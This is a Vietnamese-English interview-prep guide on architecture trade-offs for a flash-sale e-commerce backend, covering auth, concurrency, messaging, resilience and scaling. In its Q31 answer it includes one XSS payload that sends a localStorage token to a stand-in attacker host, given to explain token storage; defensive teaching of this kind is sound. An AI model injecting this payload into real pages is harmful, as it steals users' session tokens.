# Interview Preparation — Flash Sale E-Commerce

> Format mỗi câu: **Context → Options → Trade-offs → Decision → Regret**  
> Đây là framework tư duy, không phải bài học thuộc. Internalize logic, không học vẹt.

---

# PHASE 0 — Engineering Standards

---

## Q1: "Tại sao không dùng Float cho tiền?"

**Context:**
Hệ thống lưu giá sản phẩm 99,000 VND. Với Float, phép tính `99000.0 * 0.9 = 89099.99999999999` trong JavaScript.
Sau 1000 transactions, sai số tích lũy gây chênh lệch sổ sách với ngân hàng.

**Vấn đề cụ thể:**
```javascript
0.1 + 0.2 === 0.3   // false → 0.30000000000000004
1.005.toFixed(2)    // "1.00" thay vì "1.01" → làm tròn sai
```

**Options:**
- **Float / Number**: Built-in JS/TS, tiện dùng. Mất: sai số floating-point không kiểm soát được.
- **String**: Không có sai số. Mất: không thể arithmetic trực tiếp, phải parse.
- **BigInt (cents)**: `99000` = 99,000 VND. Integer math chính xác tuyệt đối. Mất: cần convert layer khi display.
- **Prisma Decimal (NUMERIC)**: Precision tùy chọn ở DB level. Mất: serialize/deserialize overhead, cần Decimal library.

**Decision:**
Chọn **integer (cents/đồng) + Prisma Decimal (NUMERIC(19,4))**.
- Mọi business logic dùng integer — không bao giờ sai số
- DB lưu `NUMERIC` để đảm bảo data integrity tại storage level
- Tạo `Money` value object bao bọc mọi arithmetic
- Chỉ convert sang string/display khi render ra UI

**Regret:**
Nếu hệ thống cần multi-currency với exchange rate → cần library như `dinero.js` chuyên biệt hơn.

---

## Q2: "AuditLog để làm gì? Tại sao không dùng logging thông thường?"

**Context:**
Admin thay đổi giá SKU từ 100k → 50k lúc 2h sáng. 1 tuần sau có dispute. Không có audit log → không chứng minh được ai làm gì.

**Sự khác nhau:**
| | Application Log | Audit Log |
|---|---|---|
| Mục đích | Debug kỹ thuật | Business accountability |
| Lưu trữ | File / ELK, rotate sau 30 ngày | DB, giữ vĩnh viễn |
| Format | Text / JSON unstructured | Structured: who/what/when/before/after |
| Query | Full-text search | SQL query theo entityId, userId |
| Delete | Được (rotate) | KHÔNG được xóa (append-only) |

**Decision:**
AuditLog là bảng **append-only** trong PostgreSQL với Row Security Policy:
```sql
-- Không ai có quyền UPDATE/DELETE audit_logs, kể cả application user
CREATE POLICY audit_log_no_update ON audit_logs FOR UPDATE USING (false);
```

**Capture các events:**
- Thay đổi giá SKU (oldPrice vs newPrice)
- Approve/reject seller application
- Cancel/refund order
- Admin action trên bất kỳ resource nào
- Login/logout/token revoke

**Regret:**
Volume lớn → AuditLog có thể trở thành bottleneck nếu write synchronously. Giải pháp: write async qua message queue, hoặc dùng PostgreSQL partitioning theo tháng.

---

## Q3: "Tại sao cần Correlation ID?"

**Context:**
User báo: "Tôi đặt hàng lúc 10:37 bị lỗi". Trong 1000 concurrent requests, làm sao tìm đúng log của request đó?

**Không có Correlation ID:**
```
[10:37:01] INFO: User 123 placed order
[10:37:01] ERROR: Database connection timeout   ← của request nào?
[10:37:01] INFO: Cart cleared for user 456
[10:37:01] WARN: Stock insufficient             ← của request nào?
```

**Có Correlation ID:**
```
[10:37:01] INFO  cid=abc-123 userId=123 action=order.placed
[10:37:01] ERROR cid=abc-123 error=db_timeout duration=5012ms
```
→ Filter `cid=abc-123` → thấy toàn bộ journey của 1 request xuyên suốt mọi services.

**Implementation:** `AsyncLocalStorage` — không cần truyền `correlationId` qua tham số:
```typescript
// Bất kỳ đâu trong codebase:
const cid = RequestContext.getCorrelationId(); // Tự động lấy từ current request
```

---

# PHASE 1 — Infrastructure

---

## Q4: "PgBouncer là gì? Tại sao cần?"

**Context:**
Prisma mặc định mở 1 connection per worker. Với 4 PM2 instances × 5 connections = 20. Bình thường OK. Nhưng Flash Sale: 1000 concurrent requests → mỗi cái giữ connection → PostgreSQL max_connections (100-200) cạn → `too many clients` error → toàn bộ API fail.

**Vấn đề của PostgreSQL connections:**
- Mỗi connection = 1 OS process/thread (~5MB RAM)
- 200 connections = 1GB RAM chỉ cho overhead kết nối
- Connection setup handshake tốn ~10ms

**PgBouncer giải quyết:**
```
1000 App Clients → PgBouncer (pool 20 connections) → PostgreSQL
```
- App clients mở/đóng connections với PgBouncer (cheap)
- PgBouncer giữ pool cố định connections với PostgreSQL (expensive)
- Transaction mode: connection chỉ bị giữ trong duration của 1 transaction

**Trade-off:**
- Session mode: 1 client = 1 DB connection suốt session → không pooling nhiều
- Transaction mode: Không dùng được `SET` session variables, prepared statements cần cấu hình thêm
- Statement mode: Chỉ single statements → không dùng được transactions

**Decision:** Transaction mode — phù hợp với Prisma vì mỗi operation là 1 transaction ngắn.

**Regret:** Nếu dùng PostgreSQL advisory locks hoặc `LISTEN/NOTIFY` → cần session mode hoặc bypass PgBouncer.

---

## Q5: "Tại sao dùng Nginx phía trước, không để NestJS expose trực tiếp?"

**Context:** Expose port 3000 trực tiếp ra internet.

**Rủi ro:**
- NestJS chưa chắc handle SSL/TLS tốt như Nginx
- Slow client attack: client gửi request từng byte một → NestJS thread bị block
- Không có static file serving (phải qua Node.js)
- Không có request buffering

**Nginx làm được:**
- TLS termination (HTTPS)
- Request buffering — buffer full request trước khi chuyển xuống NestJS
- Static file serving với zero-copy (sendfile)
- Rate limiting hardware-accelerated
- Load balancing giữa PM2 instances
- Security headers

---

# PHASE 2 — Authentication

---

## Q6: "JWT stateless tốt, nhưng làm sao revoke token ngay lập tức?"

**Context:**
User bị ban lúc 3:00 PM. Access Token expire lúc 3:15 PM. Trong 15 phút đó user vẫn có thể thực hiện actions.

**Options:**
1. **Short TTL (1 phút)**: Revoke nhanh hơn nhưng client phải refresh liên tục → tăng load Auth service.
2. **Opaque token (Session)**: Check DB/Redis mỗi request → luôn revoke được ngay. Mất: stateful, không scale tốt giữa services.
3. **JWT + Blocklist**: Khi revoke → ghi `blocklist:jti:{jti}` vào Redis TTL = thời gian còn lại token. Guard check blocklist.

**Decision:** JWT + Redis Blocklist.
- Bình thường: verify JWT signature → không cần I/O (stateless, fast)
- Khi revoke: check Redis blocklist (O(1), fast)
- Blocklist chỉ chứa revoked tokens → size nhỏ, không phải toàn bộ active tokens

**Implementation:**
```typescript
// Trong JwtAuthGuard:
const isBlocked = await redis.exists(`blocklist:jti:${payload.jti}`);
if (isBlocked) throw new UnauthorizedException('Token revoked');
```

**Regret:**
Nếu volume revocation cao (mass ban, security incident) → Redis blocklist lớn. Giải pháp: dùng `not-before` (nbf) claim — thay đổi user's `tokenVersion` trong DB, token với version cũ bị reject.

---

## Q7: "Refresh Token Rotation và Token Family là gì?"

**Context:**
Attacker steal refresh token từ user A. Dùng để lấy access token mới. Không có cơ chế detect.

**Token Rotation (đã có):**
- Mỗi lần dùng refresh token → issue cặp mới, invalidate cặp cũ.
- Nếu attacker steal và dùng trước → user's refresh token fail → user bị logout.
- Vấn đề: Không biết đây là attacker hay chỉ là race condition (user dùng 2 tab).

**Token Family (nâng cao):**
```
Initial login → familyId = "fam-abc"
Refresh #1: old_token(fam-abc, seq=1) → new_token(fam-abc, seq=2), revoke seq=1
Refresh #2: old_token(fam-abc, seq=2) → new_token(fam-abc, seq=3), revoke seq=2

ATTACK SCENARIO:
Attacker dùng seq=1 (đã bị revoke) → ALERT: Token reuse detected!
→ Revoke TOÀN BỘ family "fam-abc" → user bị logout → buộc login lại
```

**Decision:** Implement token family. `seq=1` being reused = definitive compromise signal.

---

## Q8: "Sliding Window vs Fixed Window Rate Limiting?"

**Fixed Window:**
```
Limit: 10 req/minute
Window: :00 - :59

User gửi 10 req lúc :58 → OK
User gửi 10 req lúc :01 phút sau → OK
Thực tế: 20 requests trong 3 giây → bypass limit
```

**Sliding Window:**
```
Mọi thời điểm T: đếm requests trong [T-60s, T]
→ Không bao giờ vượt limit dù window nào
```

**Implementation với Redis:**
```typescript
// Sliding Window với Sorted Set
const now = Date.now();
await redis.zremrangebyscore(key, 0, now - windowMs);  // xóa entries cũ
const count = await redis.zcard(key);
if (count >= limit) throw new TooManyRequestsException();
await redis.zadd(key, now, `${now}-${Math.random()}`);
await redis.expire(key, windowMs / 1000);
```

**Trade-off:** Sliding Window tốn memory hơn (lưu timestamp mỗi request). Fixed Window dùng 1 counter. Với rate limit cao (1000/min) → Fixed Window là acceptable.

---

# PHASE 3 — Authorization

---

## Q9: "RBAC flat vs Permission-based RBAC — khi nào cần upgrade?"

**Flat RBAC:**
```typescript
@Roles('ADMIN', 'SELLER')
updateProduct() {}
```
- Đơn giản, dễ implement
- Vấn đề: Role mới (MODERATOR) cần update code mọi endpoint

**Permission-based RBAC:**
```typescript
@Permissions('product:update')
updateProduct() {}
// MODERATOR role → assign permission 'product:update' trong DB, không cần code change
```

**Expand lên Attribute-based AC (ABAC):**
Khi cần rule phức tạp: "SELLER chỉ update product NẾU product.shopId === user.shopId VÀ product.status !== ARCHIVED"
→ RBAC không đủ → ABAC dùng policy engine (OPA - Open Policy Agent)

**Decision:** Permission-based RBAC là sweet spot cho hầu hết e-commerce. ABAC khi cần fine-grained rules phức tạp.

---

## Q10: "IDOR là gì? Cách phòng trong project?"

**IDOR (Insecure Direct Object Reference):**
```
User A: PATCH /products/prod-123 → update price = 0 (prod-123 thuộc User B)
→ Nếu chỉ check JWT valid, không check ownership → User A sửa được product của B
```

**Prevention layers:**
1. `OwnershipGuard`: `product.shopId === user.shopId`
2. Không dùng sequential IDs (dùng UUID → attacker không đoán được IDs)
3. Log mọi unauthorized access attempt → detect pattern

**Trong project:**
```typescript
// OwnershipGuard.canActivate():
const product = await productRepo.findOne(params.id);
if (product.shopId !== user.shopId && user.role !== 'ADMIN') {
  // Log attempt: ai cố access resource không thuộc mình?
  this.auditService.log({ action: 'unauthorized_access', ... });
  throw new ForbiddenException();
}
```

---

# PHASE 5 — Product & CQRS

---

## Q11: "CQRS là gì? Tại sao áp dụng cho Product?"

**Context:**
`GET /products/:id` hiện tại join 5 bảng: `products → skus → inventory → attributes → attribute_values`
→ Dưới load 1000 req/s → DB CPU spike → slow queries.

**CQRS (Command Query Responsibility Segregation):**
- **Command (Write)**: Normalized data, ACID transactions. Dùng khi CREATE/UPDATE/DELETE.
- **Query (Read)**: Denormalized, optimized cho display. Pre-computed, cached.

**Không CQRS:**
```
GET /products/:id
→ JOIN 5 tables mỗi lần
→ 50ms per query × 1000 req/s = 50,000ms total DB time/s = constant pressure
```

**Có CQRS:**
```
WRITE: POST/PATCH /products → Prisma normalized write → emit "ProductUpdated" event
READ:  GET /products/:id → Redis ProductDetailView (pre-built) → 1ms, no DB hit
                         → Cache miss → rebuild from DB một lần → cache 1 giờ
```

**ProductDetailView structure:**
```typescript
interface ProductDetailView {
  id: string;
  name: string;
  description: string;
  shop: { id: string; name: string; };
  skus: Array<{
    id: string;
    code: string;
    price: number;              // cents
    originalPrice: number;      // cents
    stock: number;              // từ inventory
    attributes: Record<string, string>; // { "Màu": "Đỏ", "Size": "XL" }
    images: string[];
  }>;
}
```

**Trade-off:**
- Được: Read cực fast, không pressure DB
- Mất: Eventual consistency (write xong → vài ms sau read mới thấy)
- Complexity: phải maintain sync giữa write model và read model

**Regret:** Nếu business cần strong consistency (financial data) → không dùng CQRS read model. Chỉ áp dụng cho catalog data.

---

## Q12: "Cursor Pagination vs Offset Pagination?"

**Offset:**
```sql
SELECT * FROM products LIMIT 20 OFFSET 10000;
-- PostgreSQL phải scan 10020 rows rồi bỏ 10000 đầu → O(N) mỗi page
```

**Cursor:**
```sql
SELECT * FROM products WHERE id > 'cursor_value' ORDER BY id LIMIT 20;
-- Index seek trực tiếp → O(log N) → consistent dù bảng có bao nhiêu rows
```

**Vấn đề thêm của Offset:**
- Page drift: Trong khi user đọc page 2, có record mới được insert → page 3 lặp lại record đã thấy
- Cursor: Snapshot tại thời điểm cursor issue → không có drift

**Trade-off Cursor:**
- Không nhảy trang được (không có "trang 5 trong 100")
- Cursor phải opaque (encode để client không manipulate): `Buffer.from(JSON.stringify({id, ts})).toString('base64')`

**Decision:** Cursor pagination cho tất cả list endpoints > 1000 records.

---

# PHASE 7 — Flash Sale & Concurrency

---

## Q13: "Race Condition trong Flash Sale — tại sao nguy hiểm?"

**Scenario không có lock:**
```
Kho SKU: 1 item
Thread A: đọc stock = 1 → check > 0 → OK
Thread B: đọc stock = 1 → check > 0 → OK
Thread A: UPDATE stock = stock - 1  → stock = 0
Thread B: UPDATE stock = stock - 1  → stock = -1 ❌ OVERSELL
```

**Tại sao `UPDATE stock = stock - 1` vẫn race condition?**
Ở application level, giữa "đọc để validate" và "write để trừ" có gap. Đây là TOCTOU (Time-of-Check-Time-of-Use) vulnerability.

---

## Q14: "Redlock vs DB Pessimistic Lock vs Optimistic Lock — chọn cái nào?"

**Pessimistic Lock (`SELECT FOR UPDATE`):**
```sql
BEGIN;
SELECT * FROM inventories WHERE sku_id = ? FOR UPDATE; -- Lock row
-- application xử lý...
UPDATE inventories SET stock = stock - 1 WHERE sku_id = ?;
COMMIT; -- Release lock
```
- Được: Đơn giản, ACID guaranteed
- Mất: DB connection bị giữ suốt lock duration. 500 concurrent orders × 200ms processing = 500 connections × 200ms → connection pool cạn

**Optimistic Lock (version column):**
```sql
UPDATE product_skus SET stock = stock-1, version = version+1
WHERE id = ? AND version = ? AND stock > 0;
-- Nếu version đã thay đổi → 0 rows affected → retry
```
- Được: Không block connections
- Mất: High contention (Flash Sale) → 90% requests retry → thundering herd → DB overload

**Redlock:**
```typescript
const lock = await redlock.acquire([`lock:sku:${skuId}`], 5000);
// DB connection chỉ bị giữ trong thời gian execute, không phải suốt lock duration
```
- Được: Lock tách khỏi DB, Redis microseconds, connection pool không bị chiếm
- Mất: Infrastructure dependency, edge case khi Redis node fail mid-lock (Redlock controversy)

**Redis Atomic DECRBY (best for Flash Sale):**
```typescript
const remaining = await redis.decrby(`sku:stock:${skuId}`, qty);
if (remaining < 0) {
  await redis.incrby(`sku:stock:${skuId}`, qty); // rollback
  throw new InsufficientStockException();
}
// Stock in Redis = source of truth during flash sale
// Sync back to DB asynchronously
```
- Được: Redis single-threaded → DECRBY atomic tự nhiên → không cần lock → throughput nhất
- Mất: Redis không phải primary store → cần sync strategy với DB

**Decision matrix:**
- Normal order: DB Optimistic Lock (low contention)
- Flash Sale: Redis DECRBY atomic → async DB sync
- Critical financial: DB Pessimistic Lock + Prisma transaction

---

## Q15: "Cache Stampede là gì? Cách phòng?"

**Cache Stampede (Thundering Herd):**
```
1. Cache key hết TTL lúc 10:00:00.000
2. 1000 requests arrive trong millisecond đó
3. Tất cả miss cache → tất cả hit DB cùng lúc
4. DB chết dưới 1000 concurrent queries
```

**Giải pháp:**

**1. Mutex Lock (Redlock):**
```typescript
// Chỉ 1 request rebuild cache, 999 request khác chờ
const lock = await redlock.acquire([`rebuild:product:${id}`], 10000);
try {
  const cached = await redis.get(key);
  if (cached) return JSON.parse(cached); // Double-check sau khi acquire lock
  const data = await db.query(...);
  await redis.setex(key, 3600, JSON.stringify(data));
  return data;
} finally {
  await lock.release();
}
```

**2. Probabilistic Early Expiration:**
Xác suất rebuild cache tăng dần khi gần hết TTL — 1 request rebuild sớm trước khi hết hạn.

**3. Background Refresh:**
Cache không expire — background job tự refresh trước khi hết TTL.

---

## Q16: "Virtual Queue / Waiting Room — tại sao cần cho Flash Sale?"

**Không có Virtual Queue:**
```
10,000 users click "Mua ngay" cùng lúc 10:00:00
→ 10,000 requests hit NestJS
→ 10,000 requests acquire Redlock (9,999 fail → retry → fail → retry)
→ Connection pool cạn
→ Tất cả timeout
→ 0 orders thành công mặc dù có 100 items trong kho
```

**Với Virtual Queue:**
```
10,000 users click → tất cả vào queue (Redis Sorted Set, score = timestamp)
Consumer lấy 50 users/giây → issue "checkout token" (UUID, TTL 5 phút)
50 users/giây checkout bình thường → NestJS handle được
9,950 users còn lại thấy "Bạn đang xếp hàng thứ X, ước tính Y phút"
```

**Implementation:**
```typescript
// Khi user click "Mua ngay":
await redis.zadd(`queue:campaign:${campaignId}`, Date.now(), userId);
const position = await redis.zrank(`queue:campaign:${campaignId}`, userId);
return { position, estimatedWait: position * 0.02 }; // 50 users/s = 0.02s/user

// Consumer cron mỗi giây:
const nextBatch = await redis.zrange(`queue:campaign:${campaignId}`, 0, 49);
for (const userId of nextBatch) {
  await redis.setex(`checkout:token:${userId}:${campaignId}`, 300, 'valid');
  await redis.zrem(`queue:campaign:${campaignId}`, userId);
  // notify user via Socket.IO: "Đến lượt bạn!"
}
```

---

# PHASE 8 — Order Processing & Messaging

---

## Q17: "RabbitMQ vs Kafka — tại sao chọn RabbitMQ?"

| Tiêu chí | RabbitMQ | Kafka |
|---|---|---|
| Model | Message Queue (push) | Event Log (pull) |
| Message lifecycle | Xóa sau ACK | Retain (configurable, default 7 ngày) |
| Replay | Không (sau ACK) | Có (từ offset bất kỳ) |
| Ordering | Per-queue FIFO | Per-partition |
| Throughput | ~50k msg/s | ~1M msg/s |
| Use case | Task distribution, work queues | Analytics, event sourcing, CDC |

**Khi nào dùng RabbitMQ:**
- Order processing (task cần execute một lần)
- Email/notification sending
- File processing jobs
- Bất kỳ "do this work" scenario

**Khi nào dùng Kafka:**
- Event sourcing (rebuild state từ event history)
- Analytics pipeline (Spark, Flink consume events)
- Multiple consumers đọc cùng event độc lập (audit, analytics, notification CÙNG LÚC)
- Audit trail (replay sau incident)

**Decision:** RabbitMQ vì use case là task distribution. Nếu sau này cần analytics pipeline → thêm Kafka song song, không cần thay thế RabbitMQ.

**Regret:** Nếu team cần xem lại lịch sử event "điều gì đã xảy ra với order X" → Kafka phù hợp hơn vì có replay. Với RabbitMQ phải dùng AuditLog thay thế.

---

## Q18: "Outbox Pattern giải quyết vấn đề gì?"

**Dual Write Problem:**
```typescript
// Không dùng Outbox:
await prisma.order.create(orderData);    // Step 1: OK
await rabbitmq.publish('order.placed');  // Step 2: CRASH → event lost forever
// Order trong DB nhưng không bao giờ được process
```

**Outbox Pattern:**
```typescript
// Dùng Outbox:
await prisma.$transaction([
  prisma.order.create(orderData),          // Step 1
  prisma.outboxEvent.create({              // Step 2 — cùng transaction
    eventType: 'OrderPlaced',
    payload: orderData,
    status: 'PENDING'
  })
]); // Atomic: cả 2 hoặc không cái nào

// Separate worker poll outbox:
const events = await prisma.outboxEvent.findMany({ where: { status: 'PENDING' } });
for (const event of events) {
  await rabbitmq.publish(event.eventType, event.payload);
  await prisma.outboxEvent.update({ where: { id: event.id }, data: { status: 'SENT' } });
}
```

**At-least-once delivery:**
Worker crash sau publish nhưng trước mark SENT → event published twice → consumer phải idempotent.

**Trade-off:**
- Được: Guaranteed delivery (at-least-once)
- Mất: Polling DB tạo load. Latency vài giây.
- Nâng cao: Thay polling bằng CDC (Debezium) → near real-time, không poll

---

## Q19: "Saga Pattern — tại sao không dùng 2-Phase Commit (2PC)?"

**2PC (Two-Phase Commit):**
```
Coordinator → Tất cả Participants: "Prepare?"
Participants → Coordinator: "Ready"
Coordinator → Tất cả: "Commit!"

Vấn đề: Coordinator crash sau Phase 1 → tất cả Participants block vô thời hạn
→ Distributed deadlock → hệ thống tê liệt
→ Payment gateway không tham gia 2PC được (external API)
```

**Saga (Choreography):**
```
OrderService: CreateOrder → emit OrderCreated
InventoryService: Listen OrderCreated → DecrementStock → emit StockDecremented
PaymentService: Listen StockDecremented → ChargeCard → emit PaymentCharged
OrderService: Listen PaymentCharged → ConfirmOrder

COMPENSATION (nếu Payment fail):
PaymentService: emit PaymentFailed
InventoryService: Listen PaymentFailed → IncrementStock (compensate)
OrderService: Listen compensated → MarkOrderFailed
```

**Saga Orchestration (alternative):**
Có 1 Orchestrator service điều phối thay vì choreography:
```
OrderOrchestrator:
  step1: call InventoryService.reserve()
  step2: call PaymentService.charge()
  step3: call OrderService.confirm()
  onFail: compensate in reverse order
```
- Choreography: Decentralized, service independence, nhưng khó trace flow
- Orchestration: Centralized control, dễ debug, nhưng Orchestrator là coupling point

**Decision:** Choreography cho project này (simpler). Khi team > 5 devs và flow phức tạp → Orchestration.

---

## Q20: "Idempotency Key — tại sao cần? Implement thế nào?"

**Problem:**
```
Client: POST /orders { items: [...] }
→ Server xử lý xong, response lost (network timeout)
→ Client retry: POST /orders { items: [...] }
→ 2 orders được tạo → user bị charge 2 lần
```

**Solution:**
```
Client: POST /orders
  Headers: { "Idempotency-Key": "uuid-generated-by-client" }

Server:
  1. Check Redis: key "idempotency:uuid-xxx" tồn tại?
  2. YES → return cached response (same as first time)
  3. NO  → process request → store result → return response
```

**Implementation states:**
```typescript
enum IdempotencyState {
  FIRST_TIME,   // Chưa thấy key này
  IN_FLIGHT,    // Đang xử lý (concurrent duplicate → return 409)
  COMPLETED     // Đã xử lý xong → return cached result
}
```

**Scope mở rộng:**
- `POST /orders`: Client-generated key, TTL 24h
- Payment webhook: `webhookEventId` từ payment provider = idempotency key
- Email: `eventId + userId` → không gửi 2 email cùng 1 event
- Stock adjustment: `adjustmentId` → không trừ kho 2 lần

---

# PHASE 9 — Payment & Webhooks

---

## Q21: "HMAC Webhook Verification — tại sao cần?"

**Không verify:**
```
Attacker gửi POST /webhooks/payment { status: "SUCCESS", orderId: "xxx" }
→ Server tin → mark order PAID → ship hàng → không thu được tiền
```

**Với HMAC:**
```
Payment Provider sign payload:
  signature = HMAC-SHA256(payload, secret_key)
  Header: X-Signature: sha256=abc123...

Server verify:
  expected = HMAC-SHA256(rawBody, secret_key)
  if (timingSafeEqual(expected, received)) → trusted
```

**Tại sao `timingSafeEqual` thay vì `===`?**
String comparison `===` dừng ngay khi tìm thấy ký tự khác → timing attack có thể đoán signature từng byte.
`timingSafeEqual` luôn compare toàn bộ string → constant time.

**Webhook idempotency:**
Payment provider có thể gửi cùng event nhiều lần (retry logic của họ):
```typescript
const eventId = req.headers['x-webhook-event-id'];
const isDuplicate = await idempotencyService.check(`webhook:${eventId}`);
if (isDuplicate) return { received: true }; // Acknowledge nhưng không xử lý
```

---

# PHASE 11 — Resilience

---

## Q22: "Circuit Breaker — tại sao cần? 3 trạng thái?"

**Không có Circuit Breaker:**
```
Elasticsearch down
→ Mỗi search request chờ timeout 30s
→ Thread pool đầy
→ Toàn bộ API bị block (không chỉ search)
→ Complete system failure vì 1 dependency
```

**Circuit Breaker States:**
```
CLOSED (normal):
  → Requests đi qua bình thường
  → Monitor failure rate
  → 5 failures trong 10s → chuyển OPEN

OPEN (tripping):
  → Tất cả requests fail-fast ngay lập tức (không chờ timeout)
  → Return fallback response
  → Sau 30s → chuyển HALF_OPEN

HALF_OPEN (testing):
  → Cho 1 request thử qua
  → Success → CLOSED (service recovered)
  → Fail → OPEN lại (service still down)
```

**Fallback trong project:**
- Elasticsearch OPEN → `ProductService` fallback sang `PostgreSQL ILIKE` query
- Redis OPEN → Database query trực tiếp (slower nhưng correct)
- RabbitMQ OPEN → Outbox pattern giữ events, retry sau

---

## Q23: "Graceful Shutdown — tại sao quan trọng?"

**Không có Graceful Shutdown:**
```
PM2 reload → SIGTERM → Node.js kill ngay
→ 50 requests đang xử lý bị drop
→ 5 Prisma transactions bị rollback
→ 3 RabbitMQ messages bị NACK → requeue (OK nhưng inconsistent state)
→ User thấy "Connection reset" error
```

**Với Graceful Shutdown:**
```
SIGTERM received:
  1. Stop HTTP server accept new connections (new requests fail-fast với 503)
  2. Wait for in-flight requests to complete (timeout 30s)
  3. Close Prisma connection pool (wait for active queries)
  4. Drain BullMQ jobs (finish current job, don't pick up new)
  5. Close RabbitMQ channel (ACK pending messages)
  6. Close Redis connection
  7. Process exit 0
```

---

# PHASE 12 — Feature Flags

---

## Q24: "Feature Flags — không phải chỉ là if/else thông thường?"

**if/else hardcoded:**
```typescript
if (process.env.ENABLE_NEW_CHECKOUT === 'true') { ... }
```
- Thay đổi cần redeploy
- Không thể rollout từng phần (5% users)
- Không kill-switch được ngay lập tức

**Feature Flag Service:**
```typescript
// Runtime, không cần redeploy:
const enabled = await featureFlags.isEnabled('new_checkout_flow', userId);

// Admin API:
PATCH /admin/feature-flags/new_checkout_flow
{ "enabled": true, "rolloutPercent": 5, "whitelist": ["user-123", "user-456"] }
```

**Use cases:**
1. **Kill switch**: Flash Sale có lỗi → `flash_sale_v2 = false` → rollback ngay không redeploy
2. **Canary release**: Enable cho 5% traffic → monitor metrics → gradually increase
3. **A/B testing**: 50/50 split để test conversion rate
4. **Beta users**: Whitelist specific userIds để test trước

---

# PHASE 16 — Microservices

---

## Q25: "JWT HS256 vs RS256 — tại sao cần RS256 cho microservices?"

**HS256 (HMAC SHA256 — Symmetric):**
```
IAM Service: sign(payload, SECRET_KEY) → token
Product Service: verify(token, SECRET_KEY) → must know SECRET_KEY
```
- Vấn đề: Mọi service cần share SECRET_KEY
- Nếu Product Service bị compromise → attacker có SECRET_KEY → có thể forge tokens

**RS256 (RSA SHA256 — Asymmetric):**
```
IAM Service:      sign(payload, PRIVATE_KEY) → token   [chỉ IAM biết]
Product Service:  verify(token, PUBLIC_KEY)  → valid   [public key = public]
```
- Product Service chỉ cần public key → compromise không cho phép forge tokens
- Private key nằm 1 nơi duy nhất (IAM Service)
- Public key có thể expose qua `GET /.well-known/jwks.json` (JWKS endpoint)

**Trade-off:**
- RS256 verify chậm hơn HS256 (~3-4x) vì RSA computation
- Cho microservices: overhead chấp nhận được, security gain rõ ràng

---

## Q26: "Contract Testing với Pact — tại sao cần?"

**Vấn đề không có Contract Testing:**
```
IAM Team: đổi gRPC response từ { userId } → { id } (rename field)
Product Team: không biết → code vẫn dùng { userId } → NullPointerException production
```

**Consumer-Driven Contract Testing:**
```
1. Product Service (Consumer) viết Pact:
   "Tôi call IAM.ValidateToken(token) và expect response: { id, role, email }"

2. Pact file được commit vào Pact Broker

3. IAM Service (Provider) verify:
   "Tôi có thực sự return { id, role, email } không?"
   → Test fail nếu IAM đổi response schema
   → CI/CD block deploy IAM nếu contract bị break
```

**Lợi ích:**
- Catch breaking changes TRƯỚC khi merge vào main
- Documentation tự động: Pact file = living documentation của interface
- Safe refactoring: Đổi internals của IAM mà không sợ break consumers

---

# CROSS-CUTTING CONCERNS

---

## Q27: "Làm thế nào để deploy không downtime?"

**Zero-downtime với PM2:**
```bash
pm2 reload app           # Rolling restart: 1 instance at a time
# Instance A: nhận SIGTERM → drain → restart
# Instance B: vẫn serve requests trong khi A restart
# Instance A done → Instance B restart
```

**Zero-downtime với DB migration:**
Không thể `ALTER TABLE ADD COLUMN NOT NULL` ngay trên production.
Dùng Expand-Contract:
```
Deploy 1: ADD COLUMN status VARCHAR (nullable) — no downtime
Backfill:  UPDATE orders SET status = 'ACTIVE' WHERE status IS NULL
Deploy 2:  Code reads new column — no downtime  
Deploy 3:  ALTER COLUMN status SET NOT NULL — safe (all rows filled)
Deploy 4:  DROP old column (sau 2 tuần verify)
```

---

## Q28: "Hệ thống của bạn scale như thế nào khi Flash Sale có 100k users?"

**Current bottlenecks và solutions:**

| Layer | Bottleneck | Solution |
|---|---|---|
| API | Single NestJS | PM2 Cluster + Nginx LB |
| DB connections | PG max_connections | PgBouncer transaction pool |
| DB read | Read pressure | Redis Cache + Read Replica |
| DB write | Write contention | Redis atomic counter + async DB write |
| Flash Sale stock | Oversell | Redis DECRBY + Virtual Queue |
| Message queue | Order processing backlog | Scale RabbitMQ consumers horizontally |
| Realtime | Socket.IO single node | Redis Adapter pub/sub |
| CDN | Image/static delivery | MinIO + CDN in front |

**Scaling path:**
```
1000 users:   Monolith + Redis + PgBouncer = OK
10k users:    + PM2 cluster + Read Replica
100k users:   + Microservices + Kafka + K8s HPA
1M users:     + Global CDN + Multi-region DB + Sharding
```

---

## Q29: "Nếu Redis down trong Flash Sale, chuyện gì xảy ra?"

**Dependency map:**
- Redis down → Rate limiting Guard fails → **giải phóng hoặc fail-open?**
- Redis down → Cache miss → mọi request hit DB → DB overload
- Redis down → Stock counter unavailable → không bán được
- Redis down → Session/token → người dùng bị logout

**Defensive design:**
```typescript
// Rate Limiting: fail-open (cho qua) khi Redis unavailable
try {
  await rateLimitGuard.check(ip);
} catch (redisError) {
  this.logger.error('Rate limit Redis unavailable', { correlationId });
  // Fail-open: allow request, log for monitoring
  // Tradeoff: tạm thời không rate limit, nhưng service vẫn chạy
}

// Cache: fail gracefully
const cached = await redis.get(key).catch(() => null); // null = cache miss
if (!cached) { /* query DB */ }

// Flash Sale stock: Circuit Breaker → fallback sang DB optimistic lock
```

**Alert:** Redis down → immediate PagerDuty alert → SRE investigate.

---

## Q30: "Làm sao bạn debug một production issue không reproduce được ở local?"

**Toolchain:**

1. **Correlation ID**: Lấy `correlationId` từ user report → filter logs trong Kibana → xem toàn bộ request trace

2. **Distributed Trace (Jaeger)**: Tìm trace theo `correlationId` → xem từng span: DB query bao nhiêu ms, Redis hit/miss, external API latency

3. **Metrics (Grafana)**: Xem Dashboard tại thời điểm incident → spike nào? P99 tăng? Error rate tăng? Queue depth?

4. **AuditLog**: Ai làm gì với resource này? → `SELECT * FROM audit_logs WHERE entity_id = 'xxx' ORDER BY created_at`

5. **Reproduce locally**: Dump production DB anonymized → load vào local → replay request

6. **Post-mortem**: Document: Timeline → Root Cause → Impact → Fix → Prevention

---

# QUICK FIRE QUESTIONS

---

## Q31: "Tại sao không lưu JWT trong localStorage?"

localStorage dễ bị XSS attack đọc:
```javascript
// XSS payload trong user-generated content:
<img src=x onerror="fetch('https://attacker.com?t='+localStorage.getItem('token'))">
```

**Better approach:**
- Access token: memory (JavaScript variable) — mất khi reload, không bị XSS steal
- Refresh token: `httpOnly; Secure; SameSite=Strict` cookie — JavaScript không đọc được

---

## Q32: "Soft Delete vs Hard Delete?"

**Hard Delete**: `DELETE FROM products WHERE id = ?`
- Vấn đề: OrderItems reference product đó → foreign key violation / orphan data
- AuditLog mất reference
- Không recover được nếu nhầm

**Soft Delete**: `UPDATE products SET deleted_at = NOW() WHERE id = ?`
